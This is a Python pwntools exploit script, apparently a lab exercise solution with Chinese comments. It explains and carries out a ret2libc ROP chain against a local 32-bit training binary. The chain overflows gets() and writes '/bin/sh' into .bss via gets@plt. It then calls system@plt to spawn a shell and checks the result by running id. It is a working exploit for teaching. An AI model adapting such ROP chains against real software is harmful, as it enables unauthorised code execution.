#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 实验2A ret2libc2 —— 程序有 gets 溢出、有 system@plt，但二进制中没有 "/bin/sh"
#
# 保护：No PIE / NX enabled / 无 canary（Partial RELRO）
# 漏洞：main 中 gets(buf)，缓冲区到返回地址的偏移经 cyclic + gdb 实测为 0x70（112）
# 利用：两次调用（重复 ROP）
#   payload = padding + gets@plt + system@plt + buf2 + buf2
#   第 1 次调用 gets(buf2)：把 "/bin/sh" 写进 .bss 中的全局缓冲区 buf2（可写可读即可，无需可执行）
#   第 2 次调用 system(buf2)：以 buf2 为参数执行 "/bin/sh"
#
# cdecl 栈布局（x86 32 位参数在栈上）：
#   [112] gets@plt       —— 覆盖 main 的返回地址，先跳 gets
#   [116] system@plt     —— gets 的“返回地址”，gets 返回后跳到这里
#   [120] buf2           —— gets 的参数（写入地址），同时是 system 的“返回地址”
#   [124] buf2           —— system 的第一个参数（此时 buf2 内容已是 "/bin/sh"）
from pwn import *
import os
import sys
import time

context(log_level='info', arch='i386', os='linux')

HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))
NAME = 'ret2libc2'

OFFSET = 0x70                 # 112，cyclic + gdb 实测（见 run_ret2libc2.log 的 gdb 段）
SHELL_CMD = b'id; echo PWNED_RET2LIBC2; pwd; exit'


def main():
    target = os.path.join(BIN, NAME)
    e = ELF(target)
    gets_plt = e.plt['gets']
    system_plt = e.plt['system']
    bss = e.bss()
    buf2 = e.symbols['buf2']

    log.info('target     = %s', target)
    log.info('offset     = %#x (%d)', OFFSET, OFFSET)
    log.info('gets@plt   = %#x', gets_plt)
    log.info('system@plt = %#x', system_plt)
    log.info('.bss       = %#x', bss)
    log.info('buf2       = %#x  （payload 中实际使用的 .bss 写入地址）', buf2)

    # 两次调用：gets 先把 "/bin/sh" 写到 buf2，再 system(buf2)
    payload = flat([
        b'A' * OFFSET,
        gets_plt,       # [112] main 的返回地址
        system_plt,     # [116] gets 的返回地址（gets 执行完跳 system）
        buf2,           # [120] gets 的参数（写到哪里），同时作为 system 的返回地址槽
        buf2,           # [124] system 的参数
    ])
    log.info('payload = %s', enhex(payload))
    log.info('栈布局: [112]=gets@plt  [116]=system@plt  [120]=buf2  [124]=buf2')

    io = process(['./' + NAME], cwd=BIN)
    io.sendline(payload)              # 第 1 次 gets：触发溢出，设置 ROP 链
    time.sleep(0.2)
    io.sendline(b'/bin/sh')           # 第 2 次 gets：把 "/bin/sh" 写入 buf2
    time.sleep(0.2)
    io.sendline(SHELL_CMD)            # system(buf2) 得到的 shell 中执行命令
    out = io.recvall(timeout=5)
    sys.stdout.write(out.decode(errors='replace'))

    ok = (b'PWNED_RET2LIBC2' in out) and (b'uid=' in out)
    log.success('ret2libc2：gets 写入 "/bin/sh" 后 system(buf2) 拿到 shell：%s', ok)
    io.close()
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
